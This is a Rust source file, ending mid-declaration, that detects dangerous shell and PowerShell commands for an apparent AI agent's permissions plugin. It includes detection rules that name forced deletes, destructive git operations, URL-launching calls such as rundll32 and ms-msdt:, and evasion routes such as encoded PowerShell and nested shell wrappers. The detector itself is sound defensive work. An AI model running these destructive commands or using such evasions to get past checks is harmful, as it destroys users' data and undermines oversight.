//! Dangerous-command detection (Apache-2.0). Generic: it only
//! names what matched; the permissions plugin decides what that means (ask even in full-access).
//!
//! Literal commands are found anywhere in a script — inside control flow, pipelines and command
//! substitutions — and shell wrappers (`bash -c`, `sudo`, `env`, `trap`) are followed up to
//! [`MAX_DEPTH`] levels. Non-literal arguments are skipped, a non-literal command name drops that
//! command.
//!
//! An `rm` whose
//! operand is an unexpanded variable or a command substitution (`rm "$DIR"`, `rm $(cat list)`,
//! ``rm `ls` ``) matches `forced_rm` even without `-f` — what it deletes can't be known up front.
//! Internally such an argument is kept as the [`DYN`] placeholder; [`literal_commands`] drops it.

use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use tree_sitter::{Node, Parser};

const MAX_DEPTH: usize = 8;
/// Scripts longer than this aren't parsed (bounded work; the permissions plugin still asks for
/// commands it can't analyze).
const MAX_SCRIPT: usize = 64 * 1024;
/// Placeholder for an argument whose value is only known at run time (`$VAR`, `${…}`, `$(…)`,
/// backquotes, `<(…)`). NUL can't occur in a real argv, so it never collides with a literal.
const DYN: &str = "\0dyn";
/// Prefix for a dynamic argument whose static text is preserved for nested script analysis
/// (`sh -c "rm -rf $DIR"` -> `"\0dyn_script:rm -rf $MARE_DYN"`), while still treated as opaque
/// dynamic input by `rm_forced` and dropped by `literal_commands`.
const DYN_SCRIPT_PREFIX: &str = "\0dyn_script:";
const OPAQUE_EXPANSION: &str = "$MARE_DYN";

fn is_dyn(w: &str) -> bool {
    w == DYN || w.starts_with(DYN_SCRIPT_PREFIX)
}

fn script_operand(w: &str) -> &str {
    w.strip_prefix(DYN_SCRIPT_PREFIX).unwrap_or(w)
}

/// The built-in rule that matched.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Match {
    /// `rm` with `-f` / `--force`, or whose operand is an unexpanded variable / substitution
    ForcedRm,
    /// Windows: `Remove-Item … -Force`, `del /f`, `rd /s /q` (cmd or PowerShell)
    WindowsForceDelete,
    /// Windows/PowerShell: ShellExecute / browser launch with a URL (`Start-Process`, `cmd /c start`, `explorer`, `rundll32`)
    WindowsShellExecute,
    /// Destructive git commands that discard uncommitted worktree changes or force-push remote
    /// history (`git reset --hard`, `git clean -f`, `git checkout -- <paths>` / `-f`, worktree
    /// `git restore`, `git push --force` / `--force-with-lease`).
    DestructiveGit,
}

impl Match {
    pub fn name(self) -> &'static str {
        match self {
            Self::ForcedRm => "forced_rm",
            Self::WindowsForceDelete => "windows_force_delete",
            Self::WindowsShellExecute => "windows_shell_execute",
            Self::DestructiveGit => "destructive_git",
        }
    }

    pub fn from_name(name: &str) -> Option<Self> {
        match name {
            "forced_rm" => Some(Self::ForcedRm),
            "windows_force_delete" => Some(Self::WindowsForceDelete),
            "windows_shell_execute" => Some(Self::WindowsShellExecute),
            "destructive_git" => Some(Self::DestructiveGit),
            _ => None,
        }
    }

    const fn bit(self) -> u8 {
        match self {
            Self::ForcedRm => 1 << 0,
            Self::WindowsForceDelete => 1 << 1,
            Self::WindowsShellExecute => 1 << 2,
            Self::DestructiveGit => 1 << 3,
        }
    }
}

/// Bitset of matched or disabled built-in dangerous-command rules.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct MatchSet(u8);

impl MatchSet {
    pub const EMPTY: Self = Self(0);
    const ALL: Self = Self((1 << 4) - 1);

    pub fn insert(&mut self, m: Match) {
        self.0 |= m.bit();
    }

    fn contains(self, m: Match) -> bool {
        (self.0 & m.bit()) != 0
    }

    fn union(&mut self, other: Self) {
        self.0 |= other.0;
    }

    fn without(self, disabled: Self) -> Self {
        Self(self.0 & !disabled.0)
    }

    /// Highest-priority match in `self` (`ForcedRm` > `WindowsForceDelete` >
    /// `WindowsShellExecute` > `DestructiveGit`), so always-ask rules take precedence over
    /// preset-scoped rules (`DestructiveGit`) when both are enabled.
    fn highest(self) -> Option<Match> {
        const ORDER: [Match; 4] =
            [Match::ForcedRm, Match::WindowsForceDelete, Match::WindowsShellExecute, Match::DestructiveGit];
        ORDER.into_iter().find(|m| (self.0 & m.bit()) != 0)
    }

    fn reached_top(self, disabled: Self) -> bool {
        let Some(top) = Self::ALL.without(disabled).highest() else {
            return true;
        };
        (self.0 & top.bit()) != 0
    }
}

/// Evaluation context for dangerous-command matching.
#[derive(Clone, Copy, Debug, Default)]
pub struct Options<'a> {
    /// Turn on Windows force-delete / ShellExecute rules (on Windows, or for PowerShell).
    pub windows: bool,
    /// Working directory of the command, used to disambiguate single-operand `git checkout <arg>`
    /// between a branch switch and a worktree file restore.
    pub cwd: Option<&'a Path>,
    /// Rules excluded by preset or `dangerous.disable` so they never mask another enabled match.
    pub disabled: MatchSet,
}

fn collect_cmds(cmds: &[Vec<String>], depth: usize, opts: Options<'_>, fail_on_depth: bool) -> MatchSet {
    let mut found = MatchSet::EMPTY;
    for argv in cmds {
        found.union(exec_match_inner(argv, depth, opts, fail_on_depth));
        if found.reached_top(opts.disabled) {
            break;
        }
    }
    found
}

/// Every literal command in `script` (bash), as argv (non-literal arguments left out).
pub fn literal_commands(script: &str) -> Vec<Vec<String>> {
    let mut cmds = parse_literal(script).unwrap_or_default();
    for c in &mut cmds {
        c.retain(|w| !is_dyn(w));
    }
    cmds
}

/// `None` when the script is too long or doesn't parse (callers that decide safety must then
/// fail closed — see [`word_scan`]).
fn parse_literal(script: &str) -> Option<Vec<Vec<String>>> {
    if script.len() > MAX_SCRIPT {
        return None;
    }
    let mut parser = Parser::new();
    parser.set_language(&tree_sitter_bash::LANGUAGE.into()).ok()?;
    let tree = parser.parse(script, None)?;
    let root = tree.root_node();
    if root.has_error() {
        return None;
    }
    let mut out = vec![];
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        if node.kind() == "command"
            && let Some(c) = literal_command(node, script)
        {
            out.push(c);
        }
        // `bash <<EOF … EOF`: a heredoc fed to a shell is shell source
        if node.kind() == "heredoc_body"
            && let Some(stmt) = node.parent().filter(|p| p.kind() == "heredoc_redirect").and_then(|p| p.parent())
            && let Some(cmd) = stmt.child_by_field_name("body").filter(|c| c.kind() == "command")
            && literal_command(cmd, script)
                .and_then(|c| c.first().map(|n| base(n)))
                .is_some_and(|n| matches!(n.as_str(), "bash" | "sh" | "zsh" | "dash" | "ksh"))
        {
            out.extend(parse_literal(node.utf8_text(script.as_bytes()).ok()?)?);
        }
        let mut cur = node.walk();
        for child in node.named_children(&mut cur) {
            stack.push(child);
        }
    }
    out.reverse();
    Some(out)
}

fn literal_command(cmd: Node, src: &str) -> Option<Vec<String>> {
    let mut words = vec![];
    let mut found = false;
    let mut cur = cmd.walk();
    for child in cmd.named_children(&mut cur) {
        if child.kind() == "command_name" {
            words.push(literal_word(child.named_child(0)?, src)?);
            found = true;
        } else if found && let Some(w) = literal_word(child, src) {
            words.push(w);
        } else if found && dynamic(child) {
            if let Some(template) = script_template(child, src) {
                words.push(format!("{DYN_SCRIPT_PREFIX}{template}"));
            } else {
                words.push(DYN.to_string());
            }
        }
    }
    found.then_some(words)
}

fn unescape_word(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut chars = raw.chars();
    while let Some(c) = chars.next() {
        if c == '\\' {
            match chars.next() {
                Some('\n') => {}
                Some(n) => out.push(n),
                None => out.push('\\'),
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn unescape_double_quoted(inner: &str) -> String {
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars();
    while let Some(c) = chars.next() {
        if c == '\\' {
            match chars.next() {
                Some('\n') => {}
                Some(n @ ('"' | '\\' | '$' | '`')) => out.push(n),
                Some(n) => {
                    out.push('\\');
                    out.push(n);
                }
                None => out.push('\\'),
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn unescape_ansi_c(inner: &str) -> String {
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars().peekable();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        match chars.next() {
            Some('a') => out.push('\x07'),
            Some('b') => out.push('\x08'),
            Some('e' | 'E') => out.push('\x1b'),
            Some('f') => out.push('\x0c'),
            Some('n') => out.push('\n'),
            Some('r') => out.push('\r'),
            Some('t') => out.push('\t'),
            Some('v') => out.push('\x0b'),
            Some(q @ ('\\' | '\'' | '"' | '?')) => out.push(q),
            Some('x') => {
                let mut val = 0u32;
                let mut count = 0;
                while count < 2 && chars.peek().is_some_and(char::is_ascii_hexdigit) {
                    val = val * 16 + chars.next().unwrap().to_digit(16).unwrap();
                    count += 1;
                }
                if count > 0 {
                    if let Some(ch) = char::from_u32(val) {
                        out.push(ch);
                    }
                } else {
                    out.push_str("\\x");
                }
            }
            Some(u @ ('u' | 'U')) => {
                let max = if u == 'u' { 4 } else { 8 };
                let mut val = 0u32;
                let mut count = 0;
                while count < max && chars.peek().is_some_and(char::is_ascii_hexdigit) {
                    val = val * 16 + chars.next().unwrap().to_digit(16).unwrap();
                    count += 1;
                }
                if count > 0 {
                    if let Some(ch) = char::from_u32(val) {
                        out.push(ch);
                    }
                } else {
                    out.push('\\');
                    out.push(u);
                }
            }
            Some(d @ '0'..='7') => {
                let mut val = d.to_digit(8).unwrap();
                for _ in 0..2 {
                    if let Some(&nx) = chars.peek()
                        && ('0'..='7').contains(&nx)
                    {
                        val = val * 8 + nx.to_digit(8).unwrap();
                        chars.next();
                    } else {
                        break;
                    }
                }
                if let Some(ch) = char::from_u32(val & 0xff) {
                    out.push(ch);
                }
            }
            Some('c') => {
                if let Some(ctrl) = chars.next() {
                    let b = (ctrl as u32) & 0x1f;
                    if let Some(ch) = char::from_u32(b) {
                        out.push(ch);
                    }
                }
            }
            Some(other) => {
                out.push('\\');
                out.push(other);
            }
            None => out.push('\\'),
        }
    }
    out
}

fn literal_word(node: Node, src: &str) -> Option<String> {
    let text = || node.utf8_text(src.as_bytes()).ok().map(str::to_owned);
    match node.kind() {
        "word" | "number" => {
            let mut c = node.walk();
            node.named_children(&mut c).next().is_none().then(text).flatten().map(|s| unescape_word(&s))
        }
        "string" => {
            let mut c = node.walk();
            if node.named_children(&mut c).any(|p| p.kind() != "string_content") {
                return None;
            }
            let raw = text()?;
            Some(unescape_double_quoted(raw.strip_prefix('"')?.strip_suffix('"')?))
        }
        "raw_string" => Some(text()?.strip_prefix('\'')?.strip_suffix('\'')?.to_string()),
        "ansi_c_string" => Some(unescape_ansi_c(text()?.strip_prefix("$'")?.strip_suffix('\'')?)),
        "concatenation" => {
            let mut s = String::new();
            let mut c = node.walk();
            for part in node.named_children(&mut c) {
                s.push_str(&literal_word(part, src)?);
            }
            (!s.is_empty()).then_some(s)
        }
        _ => None,
    }
}

/// Whether a tree-sitter bash node represents a dynamic shell expansion or substitution whose
/// runtime value is unknown statically. Shared by `dynamic()` and `script_template()` so direct
/// arguments and nested script operands classify expansions identically.
fn is_expansion_node(kind: &str) -> bool {
    matches!(
        kind,
        "simple_expansion" | "expansion" | "command_substitution" | "process_substitution" | "arithmetic_expansion"
    )
}

/// Preserve static text inside a dynamic `string` or `concatenation` for nested script analysis,
/// replacing expansions/substitutions with an opaque `$MARE_DYN` placeholder. Returns `None` when
/// no static text is present (e.g. a bare `"$VAR"`).
fn script_template(node: Node, src: &str) -> Option<String> {
    fn visit(node: Node, src: &str, out: &mut String, has_static: &mut bool) -> bool {
        if let Some(lit) = literal_word(node, src) {
            if !lit.is_empty() {
                *has_static = true;
                out.push_str(&lit);
            }
            return true;
        }
        if is_expansion_node(node.kind()) {
            out.push_str(OPAQUE_EXPANSION);
            return true;
        }
        match node.kind() {
            "string" => {
                let mut c = node.walk();
                for child in node.named_children(&mut c) {
                    if child.kind() == "string_content" {
                        let Ok(raw) = child.utf8_text(src.as_bytes()) else { return false };
                        let unescaped = unescape_double_quoted(raw);
                        if !unescaped.is_empty() {
                            *has_static = true;
                            out.push_str(&unescaped);
                        }
                    } else if !visit(child, src, out, has_static) {
                        return false;
                    }
                }
                true
            }
            "concatenation" => {
                let mut c = node.walk();
                for part in node.named_children(&mut c) {
                    if !visit(part, src, out, has_static) {
                        return false;
                    }
                }
                true
            }
            _ => false,
        }
    }
    let mut out = String::new();
    let mut has_static = false;
    (visit(node, src, &mut out, &mut has_static) && has_static).then_some(out)
}

/// An argument whose value comes from an expansion or substitution (redirects and other
/// non-argument children are not arguments).
fn dynamic(node: Node) -> bool {
    if is_expansion_node(node.kind()) {
        return true;
    }
    match node.kind() {
        "string" | "concatenation" => {
            let mut c = node.walk();
            node.named_children(&mut c).any(dynamic)
        }
        _ => false,
    }
}

fn base(raw: &str) -> String {
    let b = raw.rsplit(['/', '\\']).next().unwrap_or(raw).to_ascii_lowercase();
    for suffix in [".exe", ".cmd", ".bat", ".com"] {
        if let Some(s) = b.strip_suffix(suffix) {
            return s.to_string();
        }
    }
    b
}

/// The highest-priority enabled built-in rule a command (as written for `shell`, "bash" or
/// "powershell") matches. `windows` turns on the Windows force-delete rules (on Windows, or for
/// PowerShell).
pub fn dangerous(command: &str, powershell: bool, windows: bool) -> Option<Match> {
    dangerous_with_options(command, powershell, Options { windows, ..Options::default() })
}

/// Evaluate built-in dangerous-command rules with working directory and disabled-rule filtering.
pub fn dangerous_with_options(command: &str, powershell: bool, opts: Options<'_>) -> Option<Match> {
    let found = if powershell {
        ps_dangerous(command, 0, opts)
    } else {
        match parse_literal(command) {
            Some(cmds) => collect_cmds(&cmds, 0, opts, true),
            None => word_scan(command, opts),
        }
    };
    found.without(opts.disabled).highest()
}

/// Evaluate the built-in dangerous-command rules against an already split `argv` vector.
pub fn dangerous_argv(argv: &[String], windows: bool) -> Option<Match> {
    dangerous_argv_with_options(argv, Options { windows, ..Options::default() })
}

/// Evaluate built-in dangerous-command rules against an already split `argv` vector with options.
pub fn dangerous_argv_with_options(argv: &[String], opts: Options<'_>) -> Option<Match> {
    exec_match_inner(argv, 0, opts, true).without(opts.disabled).highest()
}

/// Fail-closed fallback for scripts that are too long or don't parse: plain words, split on
/// whitespace, quotes and shell punctuation, with no grammar. A forced delete is reported when
/// its pieces appear in the same `;`/`&`/`|`/newline-separated stretch; quoting can only make
/// this over-report, never hide a command.
fn word_scan(script: &str, opts: Options<'_>) -> MatchSet {
    // a backquote ends the segment before it: leave a `$` there so `rm `ls`` still shows an
    // expanded operand
    let norm = script.replace('`', " $`");
    let mut found = MatchSet::EMPTY;
    for seg in norm.split([';', '&', '|', '\n', '\r', '(', ')', '`', '{', '}']) {
        let words: Vec<String> = seg
            .split(|c: char| c.is_whitespace() || matches!(c, '\'' | '"' | '<' | '>'))
            .filter(|w| !w.is_empty())
            .map(|w| if w.contains('$') { DYN.to_string() } else { unescape_word(w) })
            .collect();
        for i in 0..words.len() {
            if i == 0 || !words[i - 1].starts_with('-') {
                found.union(exec_match_inner(&words[i..], MAX_DEPTH, opts, false));
                if found.reached_top(opts.disabled) {
                    return found;
                }
            }
        }
    }
    found
}

fn script_match_inner(script: &str, depth: usize, opts: Options<'_>, fail_on_depth: bool) -> MatchSet {
    if depth >= MAX_DEPTH {
        let mut found = MatchSet::EMPTY;
        if fail_on_depth {
            found.insert(Match::ForcedRm);
        }
        return found;
    }
    match parse_literal(script) {
        Some(cmds) => collect_cmds(&cmds, depth + 1, opts, fail_on_depth),
        None => word_scan(script, opts),
    }
}

fn exec_match_inner(argv: &[String], depth: usize, opts: Options<'_>, fail_on_depth: bool) -> MatchSet {
    let mut found = MatchSet::EMPTY;
    if argv.is_empty() {
        return found;
    }
    if depth > MAX_DEPTH {
        if fail_on_depth {
            found.insert(Match::ForcedRm);
        }
        return found;
    }
    let cmd = base(&argv[0]);
    let rest = &argv[1..];
    match cmd.as_str() {
        "rm" if rm_forced(rest) => {
            found.insert(Match::ForcedRm);
            return found;
        }
        "git" if !opts.disabled.contains(Match::DestructiveGit) && git_destructive(rest, opts.cwd) => {
            found.insert(Match::DestructiveGit);
            return found;
        }
        "eval" => {
            let body = if rest.first().is_some_and(|a| a == "--") { &rest[1..] } else { rest };
            if !body.is_empty() {
                let joined = body.iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" ");
                return script_match_inner(&joined, depth, opts, fail_on_depth);
            }
        }
        // wrappers that run their operand: skip their own options (and option values), then
        // check the wrapped command
        _ if is_wrapper(&cmd) => {
            if let Some(i) = wrapped_start(&cmd, rest) {
                return exec_match_inner(&rest[i.min(rest.len())..], depth + 1, opts, fail_on_depth);
            }
            if cmd == "env"
                && let Some(payload) = env_split_string_payload(rest)
            {
                return script_match_inner(&payload, depth, opts, fail_on_depth);
            }
        }
        // find … -delete, find … -exec[dir] <cmd> … ;|+
        "find" => {
            if rest.iter().any(|a| a == "-delete") {
                found.insert(Match::ForcedRm);
                if found.reached_top(opts.disabled) {
                    return found;
                }
            }
            let mut it = rest.iter();
            while let Some(a) = it.next() {
                if matches!(a.as_str(), "-exec" | "-execdir" | "-ok" | "-okdir") {
                    let inner: Vec<String> =
                        it.by_ref().take_while(|w| !matches!(w.as_str(), ";" | "\\;" | "+")).cloned().collect();
                    found.union(exec_match_inner(&inner, depth + 1, opts, fail_on_depth));
                    if found.reached_top(opts.disabled) {
                        return found;
                    }
                }
            }
            return found;
        }
        // trap [--] '<action>' …: the action is shell source
        "trap" => {
            let i = usize::from(rest.first().is_some_and(|a| a == "--"));
            let Some(action) = rest.get(i).filter(|a| !a.starts_with('-')) else {
                return found;
            };
            return script_match_inner(script_operand(action), depth, opts, fail_on_depth);
        }
        // bash -c / -lc / -o errexit -c / -c -- / -c -l '<script>' (and sh, zsh, …)
        "bash" | "sh" | "zsh" | "dash" | "ksh" | "ash" => {
            let mut saw_c = false;
            let mut script = None;
            let mut it = rest.iter();
            while let Some(a) = it.next() {
                if a == "--" {
                    script = it.next();
                    break;
                }
                if matches!(a.as_str(), "-o" | "+o" | "-O" | "+O") {
                    let _ = it.next();
                    continue;
                }
                if (a.starts_with('-') || a.starts_with('+')) && a.len() > 1 {
                    if a.starts_with('-') && !a.starts_with("--") && a.contains('c') {
                        saw_c = true;
                    }
                    continue;
                }
                script = Some(a);
                break;
            }
            if saw_c && let Some(s) = script {
                return script_match_inner(script_operand(s), depth, opts, fail_on_depth);
            }
        }
        // pwsh / powershell run cross-platform (Linux/macOS/Windows) and support `-Force` deletes
        "pwsh" | "powershell" => {
            if let Some(encoded) = ps_encoded_command(rest) {
                return match decode_ps_encoded_command(&encoded) {
                    Some(decoded) => ps_dangerous(&decoded, depth + 1, opts),
                    None => {
                        if fail_on_depth {
                            found.insert(Match::WindowsForceDelete);
                        }
                        found
                    }
                };
            }
            let script = rest
                .iter()
                .position(|a| ps_flag_prefix(a, "-c", "-command"))
                .map(|p| rest[p + 1..].iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" "))
                .unwrap_or_else(|| rest.iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" "));
            return ps_dangerous(&script, depth + 1, opts);
        }
        _ => {}
    }
    if opts.windows {
        if cmd == "cmd" && cmd_force_delete(rest) {
            found.insert(Match::WindowsForceDelete);
        }
        let flag = |f: &str| rest.iter().any(|a| a.eq_ignore_ascii_case(f));
        if matches!(cmd.as_str(), "del" | "erase") && flag("/f") {
            found.insert(Match::WindowsForceDelete);
        }
        if matches!(cmd.as_str(), "rd" | "rmdir") && flag("/s") && flag("/q") {
            found.insert(Match::WindowsForceDelete);
        }
        if shell_execute_url(argv) {
            found.insert(Match::WindowsShellExecute);
        }
    }
    found
}

/// Wrappers shared by dangerous-command analysis and permission rule parsing.
fn is_wrapper(cmd: &str) -> bool {
    matches!(
        cmd,
        "sudo"
            | "doas"
            | "env"
            | "command"
            | "exec"
            | "nohup"
            | "nice"
            | "timeout"
            | "xargs"
            | "time"
            | "stdbuf"
            | "chronic"
            | "busybox"
    )
}

/// Peel known command wrappers for conservative deny/prompt matching. Never use this for allow rules.
pub fn unwrap_argv(argv: &[String]) -> Vec<String> {
    let mut rest = argv;
    for _ in 0..MAX_DEPTH {
        let Some(first) = rest.first() else { break };
        let name = base(first);
        if !is_wrapper(&name) || rest.len() < 2 {
            break;
        }
        let Some(offset) = wrapped_start(&name, &rest[1..]) else {
            break;
        };
        rest = &rest[(1 + offset).min(rest.len())..];
    }
    rest.to_vec()
}

/// `command -v` / `command -V` (including combined flags like `-pv`) is a lookup/query, not
/// command execution.
fn is_command_query(rest: &[String]) -> bool {
    for a in rest {
        if a == "--" {
            return false;
        }
        if a.starts_with('-') && a.len() > 1 {
            if !a.starts_with("--") && a[1..].contains(['v', 'V']) {
                return true;
            }
        } else {
            return false;
        }
    }
    false
}

fn env_long_flag_matches(flag: &str, full: &str) -> bool {
    flag.starts_with("--") && flag.len() >= 3 && full.starts_with(flag)
}

fn env_long_flag_takes_value(flag: &str) -> bool {
    env_long_flag_matches(flag, "--unset")
        || env_long_flag_matches(flag, "--chdir")
        || env_long_flag_matches(flag, "--argv0")
}

/// Index of the wrapped command in a wrapper's arguments: its options, the values of options
/// that take one, `NAME=value` (env) and the duration (timeout) are skipped. Returns `None` when
/// the invocation is not a command-execution wrapper (e.g. `command -v` / `command -V`).
fn wrapped_start(wrapper: &str, rest: &[String]) -> Option<usize> {
    if wrapper == "command" && is_command_query(rest) {
        return None;
    }
    if wrapper == "env" && env_split_string(rest).is_some() {
        return None;
    }
    let takes_value: &[&str] = match wrapper {
        "sudo" => &["-u", "-g", "-U", "-C", "-D", "-h", "-p", "-r", "-t", "-T", "--user", "--group"],
        "doas" => &["-u", "-C"],
        "env" => &["-u", "--unset", "-C", "--chdir", "-P", "-a", "--argv0"],
        "nice" => &["-n", "--adjustment"],
        "timeout" => &["-s", "--signal", "-k", "--kill-after"],
        "xargs" => &["-I", "-L", "-n", "-P", "-s", "-d", "-E", "-a", "--delimiter", "--max-args"],
        "exec" => &["-a"],
        "stdbuf" => &["-i", "-o", "-e"],
        _ => &[],
    };
    let mut i = 0;
    while let Some(a) = rest.get(i) {
        if a == "--" {
            return Some(i + 1);
        }
        if takes_value.contains(&a.as_str()) || (wrapper == "env" && env_long_flag_takes_value(a)) {
            i += 2;
        } else if a.starts_with('-') && a.len() > 1 {
            i += 1;
        } else if wrapper == "env" && a.split_once('=').is_some_and(|(n, _)| !n.is_empty()) {
            i += 1;
        } else if wrapper == "timeout" && a.trim_end_matches(['s', 'm', 'h', 'd']).parse::<f64>().is_ok() {
            return Some(i + 1);
        } else {
            break;
        }
    }
    Some(i)
}

/// Inspect leading `env` options for `-S` / `--split-string` (including GNU long-option prefix
/// abbreviations such as `--s` / `--split` and bundled short flags such as `-iS` or `-vS...`,
/// while ignoring non-`-S` value-taking flags like `-uS` or `--unset` and stopping at `--` or the
/// first operand/`NAME=VAL`). Returns `Some(Some(payload))` when an explicit payload is present,
/// `Some(None)` when `-S`/`--split-string` appears without a payload, or `None` when no
/// split-string option precedes the wrapped command.
pub(crate) fn env_split_string(rest: &[String]) -> Option<Option<String>> {
    let mut i = 0;
    while i < rest.len() {
        let raw = script_operand(&rest[i]);
        if raw == "--" {
            return None;
        }
        if raw.starts_with("--") {
            let (flag, inline) = match raw.split_once('=') {
                Some((f, v)) => (f, Some(v)),
                None => (raw, None),
            };
            if env_long_flag_matches(flag, "--split-string") {
                return if let Some(v) = inline {
                    Some((!v.is_empty()).then(|| v.to_string()))
                } else {
                    Some(rest.get(i + 1).map(|s| script_operand(s).to_string()).filter(|s| !s.is_empty()))
                };
            }
            if inline.is_none() && env_long_flag_takes_value(flag) {
                i += 2;
                continue;
            }
            i += 1;
            continue;
        }
        if raw.starts_with('-') && raw.len() > 1 {
            if matches!(raw, "-u" | "-C" | "-P" | "-a") {
                i += 2;
                continue;
            }
            let short = &raw[1..];
            for (byte_idx, ch) in short.char_indices() {
                if matches!(ch, 'u' | 'C' | 'P' | 'a') {
                    if byte_idx + ch.len_utf8() == short.len() {
                        i += 1;
                    }
                    break;
                }
                if ch == 'S' {
                    let after = byte_idx + 1;
                    if after < short.len() {
                        return Some(Some(short[after..].to_string()));
                    }
                    return Some(rest.get(i + 1).map(|s| script_operand(s).to_string()).filter(|s| !s.is_empty()));
                }
            }
            i += 1;
            continue;
        }
        return None;
    }
    None
}

pub(crate) fn env_has_split_string(argv: &[String]) -> bool {
    argv.first().is_some_and(|a| base(a) == "env") && env_split_string(&argv[1..]).is_some()
}

fn env_split_string_payload(rest: &[String]) -> Option<String> {
    env_split_string(rest).flatten()
}

fn ps_flag_prefix(arg: &str, min_prefix: &str, full: &str) -> bool {
    let lower = arg.to_ascii_lowercase();
    let name = lower.split(':').next().unwrap_or(&lower);
    let name = name.strip_prefix('/').map(|s| format!("-{s}")).unwrap_or_else(|| name.to_string());
    name.starts_with(min_prefix) && full.starts_with(&name)
}

fn ps_encoded_command(rest: &[String]) -> Option<String> {
    for (i, a) in rest.iter().enumerate() {
        let lower = a.to_ascii_lowercase();
        let norm = lower.strip_prefix('/').map(|s| format!("-{s}")).unwrap_or(lower);
        let flag = norm.split(':').next().unwrap_or(&norm);
        if (flag == "-e" || flag == "-ec" || (flag.starts_with("-en") && "-encodedcommand".starts_with(flag)))
            && !ps_flag_prefix(a, "-ex", "-executionpolicy")
        {
            if let Some((_, inline)) = a.split_once(':') {
                return Some(inline.to_string());
            }
            return rest.get(i + 1).cloned();
        }
    }
    None
}

fn decode_ps_encoded_command(b64: &str) -> Option<String> {
    use base64::Engine as _;
    let bytes = base64::engine::general_purpose::STANDARD.decode(b64.trim()).ok()?;
    if bytes.is_empty() || !bytes.len().is_multiple_of(2) {
        return None;
    }
    let u16s: Vec<u16> = bytes.as_chunks::<2>().0.iter().copied().map(u16::from_le_bytes).collect();
    String::from_utf16(&u16s).ok()
}

fn tokenize_ps(script: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut in_word = false;
    let mut chars = script.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '`' => {
                in_word = true;
                if let Some(n) = chars.next()
                    && n != '\n'
                    && n != '\r'
                {
                    cur.push(n);
                }
            }
            '\'' => {
                in_word = true;
                while let Some(ch) = chars.next() {
                    if ch == '\'' {
                        if chars.peek() == Some(&'\'') {
                            chars.next();
                            cur.push('\'');
                        } else {
                            break;
                        }
                    } else {
                        cur.push(ch);
                    }
                }
            }
            '"' => {
                in_word = true;
                while let Some(ch) = chars.next() {
                    if ch == '`' {
                        if let Some(n) = chars.next() {
                            cur.push(n);
                        }
                    } else if ch == '"' {
                        break;
                    } else {
                        cur.push(ch);
                    }
                }
            }
            ';' | '|' | '&' | '\n' | '\r' => {
                if in_word {
                    out.push(std::mem::take(&mut cur));
                    in_word = false;
                }
                out.push(c.to_string());
            }
            c if c.is_whitespace() => {
                if in_word {
                    out.push(std::mem::take(&mut cur));
                    in_word = false;
                }
            }
            other => {
                in_word = true;
                cur.push(other);
            }
        }
    }
    if in_word {
        out.push(cur);
    }
    out
}

fn ps_dangerous(script: &str, depth: usize, opts: Options<'_>) -> MatchSet {
    let mut found = MatchSet::EMPTY;
    if depth > MAX_DEPTH {
        found.insert(Match::WindowsForceDelete);
        return found;
    }
    let words = tokenize_ps(script);
    if force_delete_cmdlet(&words) {
        found.insert(Match::WindowsForceDelete);
    }
    if words.split(|w| matches!(w.as_str(), ";" | "|" | "&" | "\n" | "\r")).any(|seg| {
        if seg.is_empty() {
            return false;
        }
        let c = base(&seg[0]);
        let r = &seg[1..];
        (c == "cmd" && cmd_force_delete(r))
            || (matches!(c.as_str(), "del" | "erase") && r.iter().any(|a| a.eq_ignore_ascii_case("/f")))
            || (matches!(c.as_str(), "rd" | "rmdir")
                && r.iter().any(|a| a.eq_ignore_ascii_case("/s"))
                && r.iter().any(|a| a.eq_ignore_ascii_case("/q")))
            || (opts.windows && c == "rm" && rm_forced(r))
    }) {
        found.insert(Match::WindowsForceDelete);
    }
    if words.split(|w| matches!(w.as_str(), ";" | "|" | "&" | "\n" | "\r")).any(shell_execute_url) {
        found.insert(Match::WindowsShellExecute);
    }
    if !opts.disabled.contains(Match::DestructiveGit)
        && words
            .split(|w| matches!(w.as_str(), ";" | "|" | "&" | "\n" | "\r"))
            .any(|seg| seg.first().is_some_and(|c| base(c) == "git") && git_destructive(&seg[1..], opts.cwd))
    {
        found.insert(Match::DestructiveGit);
    }
    found
}

fn contains_url_scheme(s: &str) -> bool {
    let lower = s.to_ascii_lowercase();
    lower.contains("http://")
        || lower.contains("https://")
        || lower.contains("file://")
        || lower.contains("ftp://")
        || lower.contains("ms-msdt:")
}

fn shell_execute_url(seg: &[String]) -> bool {
    if seg.is_empty() {
        return false;
    }
    let cmd = base(&seg[0]);
    let rest = &seg[1..];
    if matches!(cmd.as_str(), "start-process" | "saps" | "start" | "invoke-item" | "ii" | "explorer") {
        return rest.iter().any(|a| contains_url_scheme(a));
    }
    if cmd == "cmd" {
        let joined = rest.join(" ");
        let lower = joined.to_ascii_lowercase();
        if lower.contains("start ") && contains_url_scheme(&lower) {
            return true;
        }
    }
    if cmd == "rundll32" {
        let joined = rest.join(" ").to_ascii_lowercase();
        if joined.contains("fileprotocolhandler") && contains_url_scheme(&joined) {
            return true;
        }
    }
    false
}

/// `-f` / `--force` before `--`, or any operand that is an unexpanded variable / substitution.
fn rm_forced(args: &[String]) -> bool {
    args.iter().any(|a| is_dyn(a))
        || args
            .iter()
            .take_while(|a| a.as_str() != "--")
            .any(|a| a == "--force" || a.strip_prefix('-').is_some_and(|f| !f.starts_with('-') && f.contains('f')))
}

#[derive(Clone, Copy, Debug)]
enum GitArg<'a> {
    Long(&'a str, Option<&'a str>),
    Negated(&'a str),
    Short(char),
    Operand(&'a str),
    Pathspec(&'a str),
}

struct GitInvocation<'a> {
    sub: &'a str,
    args: &'a [String],
    dirs: Vec<&'a str>,
    unknown_dir: bool,
    git_dir: Option<&'a str>,
}

const RESET_LONG_OPTIONS: &[&str] = &[
